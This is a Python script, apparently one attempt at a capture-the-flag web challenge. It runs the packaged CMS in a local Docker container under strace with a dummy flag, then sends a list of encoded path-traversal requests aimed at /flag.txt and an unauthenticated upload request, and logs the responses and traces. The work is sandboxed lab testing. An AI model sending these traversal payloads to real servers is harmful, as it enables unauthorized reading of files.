#!/usr/bin/env python3
import json
import os
import shutil
import socket
import subprocess
import time
import urllib.error
import urllib.request
import zipfile
from pathlib import Path

CHAL = Path(__file__).resolve().parents[2]
ATTEMPT = Path(__file__).resolve().parent
OUT = ATTEMPT / "unauth_http_fs_trace"
RUNTIME = OUT / "runtime"
DIST_COPY = OUT / "dist_copy"
ZIP_PATH = CHAL / "handout" / "dist.zip"
NAME = "whcms-codex09-httpfs"
IMAGE = os.environ.get("WHCMS_IMAGE", "whcms-codex03-init:latest")
SRC_RUNTIME = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"


def docker_env():
    env = os.environ.copy()
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    return env


def run(cmd, **kwargs):
    return subprocess.run(
        cmd,
        text=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        env=docker_env(),
        **kwargs,
    )


def rel(p: Path) -> str:
    return str(p.relative_to(CHAL))


def free_port():
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


def wait_http_ready(proc, port, timeout=75):
    deadline = time.time() + timeout
    last = None
    while time.time() < deadline:
        if proc.poll() is not None:
            raise RuntimeError(f"docker exited before HTTP was ready rc={proc.returncode}")
        try:
            resp = http_request("GET", f"http://127.0.0.1:{port}/", timeout=2)
            if resp.get("status") == 200:
                return
            last = resp
        except Exception as exc:
            last = exc
            time.sleep(0.25)
    raise RuntimeError(f"HTTP not ready on {port}: {last}")


def http_request(method, url, body=None, headers=None, timeout=8):
    data = body.encode() if isinstance(body, str) else body
    req = urllib.request.Request(url, data=data, headers=headers or {}, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            raw = resp.read()
            return {
                "status": resp.status,
                "headers": dict(resp.headers),
                "body_len": len(raw),
                "body_sample": raw[:300].decode("utf-8", "replace"),
            }
    except urllib.error.HTTPError as exc:
        raw = exc.read()
        return {
            "status": exc.code,
            "headers": dict(exc.headers),
            "body_len": len(raw),
            "body_sample": raw[:300].decode("utf-8", "replace"),
        }
    except Exception as exc:
        return {"error": repr(exc)}


def prepare():
    if OUT.exists():
        shutil.rmtree(OUT)
    OUT.mkdir(parents=True)
    RUNTIME.mkdir()
    with zipfile.ZipFile(ZIP_PATH) as zf:
        for name in zf.namelist():
            if name.startswith("dist/"):
                zf.extract(name, OUT)
    (OUT / "dist").rename(DIST_COPY)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    for relpath in [
        "data/whcms.sqlite",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        dst = RUNTIME / relpath
        dst.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(SRC_RUNTIME / relpath, dst)


def start_stack(port):
    # No challenge binary executes on the host. The packaged app and strace run inside Docker.
    script = f"""
set -euo pipefail
apt-get update >/tmp/apt.log 2>&1
apt-get install -y --no-install-recommends strace curl sqlite3 >/tmp/apt2.log 2>&1
printf '%s\\n' 'NHNC{{TRACE_LOCAL_FLAG}}' >/flag.txt
chown root:root /flag.txt
chmod 0400 /flag.txt
export APP_ROOT=/app
export DATA_DIR=/app/data
export CONFIG_DIR=/app/config
export LOG_DIR=/app/logs
export UPLOAD_DIR=/app/uploads
export DB_PATH=/app/data/whcms.sqlite
export PUBLIC_KEY_PATH=/app/config/uov_public.bin
export PRIVATE_KEY_PATH=/run/whcms/uov_private.json
export SIGNER_SECRET_PATH=/run/whcms/signer_secret
export SIGNER_URL=http://127.0.0.1:9100
export HTTP_PORT=3000
export SIGNER_PORT=9100
export WS_SOCKET_PATH=/run/whcms/whws.sock
mkdir -p /app/data /app/config /app/logs /app/uploads /run/whcms
chown -R whcms:whcms /app/data /app/config /app/logs /app/uploads /run/whcms
gosu whcms /app/bin/whcms-signer >/work/{rel(OUT / 'signer.stdout')} 2>/work/{rel(OUT / 'signer.stderr')} &
gosu whcms /app/bin/whws >/work/{rel(OUT / 'whws.stdout')} 2>/work/{rel(OUT / 'whws.stderr')} &
strace -ff -s 220 -e trace=file,process,network -o /work/{rel(OUT / 'strace_web')} gosu whcms /app/bin/whcms-web >/work/{rel(OUT / 'web.stdout')} 2>/work/{rel(OUT / 'web.stderr')} &
wait
"""
    cmd = [
        "docker",
        "run",
        "--rm",
        "--name",
        NAME,
        "-p",
        f"127.0.0.1:{port}:3000",
        "-v",
        f"{CHAL}:/work",
        "-v",
        f"{RUNTIME / 'data'}:/app/data",
        "-v",
        f"{RUNTIME / 'config'}:/app/config",
        "-v",
        f"{RUNTIME / 'logs'}:/app/logs",
        "-v",
        f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{RUNTIME / 'run'}:/run/whcms",
        "--platform",
        "linux/amd64",
        "--entrypoint",
        "/bin/bash",
        IMAGE,
        "-lc",
        script,
    ]
    proc = subprocess.Popen(
        cmd,
        stdout=(OUT / "docker.stdout").open("wb"),
        stderr=(OUT / "docker.stderr").open("wb"),
        env=docker_env(),
    )
    wait_http_ready(proc, port, timeout=90)
    return proc


def collect_strace():
    rows = []
    for path in sorted(OUT.glob("strace_web*")):
        txt = path.read_text(errors="replace")
        interesting = []
        for line in txt.splitlines():
            if any(s in line for s in ["/flag", "readflag", "/app/", "/run/whcms", "/proc/self", "openat", "newfstatat", "execve"]):
                interesting.append(line)
        rows.append({"file": path.name, "interesting": interesting[:500]})
    return rows


def main():
    prepare()
    port = free_port()
    proc = start_stack(port)
    base = f"http://127.0.0.1:{port}"
    paths = [
        "/",
        "/post/1",
        "/post/2",
        "/login",
        "/dashboard",
        "/public-key",
        "/assets/style.css",
        "/assets/realtime.js",
        "/assets/../views/login.html",
        "/assets/%2e%2e/views/login.html",
        "/assets/%252e%252e/views/login.html",
        "/assets//../views/login.html",
        "/assets/../../../flag.txt",
        "/assets/%2e%2e/%2e%2e/%2e%2e/flag.txt",
        "/assets/..%2f..%2f..%2fflag.txt",
        "/public-key/..%2f..%2f..%2fflag.txt",
        "/public-key%2f..%2f..%2f..%2fflag.txt",
        "/%2e%2e/%2e%2e/%2e%2e/flag.txt",
        "/readflag",
        "/flag.txt",
    ]
    responses = []
    for path in paths:
        responses.append({"method": "GET", "path": path, "response": http_request("GET", base + path)})
    responses.append(
        {
            "method": "POST",
            "path": "/upload unauth multipart-ish",
            "response": http_request("POST", base + "/upload", body="folder=x.png", headers={"Content-Type": "application/x-www-form-urlencoded"}),
        }
    )
    time.sleep(1)
    run(["docker", "rm", "-f", NAME], timeout=15)
    try:
        proc.wait(timeout=10)
    except subprocess.TimeoutExpired:
        proc.kill()
    strace = collect_strace()
    flag_like = []
    for row in responses:
        body = row["response"].get("body_sample", "")
        if "NHNC{" in body or "flag" in body.lower() or "local-test-flag" in body:
            flag_like.append(row)
    report = {"responses": responses, "flag_like": flag_like, "strace": strace}
    (OUT / "report.json").write_text(json.dumps(report, indent=2) + "\n")
    summary = {
        "response_count": len(responses),
        "flag_like_count": len(flag_like),
        "port": port,
        "statuses": {r["path"]: r["response"].get("status", r["response"].get("error")) for r in responses},
        "strace_files": [r["file"] for r in strace],
    }
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))


if __name__ == "__main__":
    main()
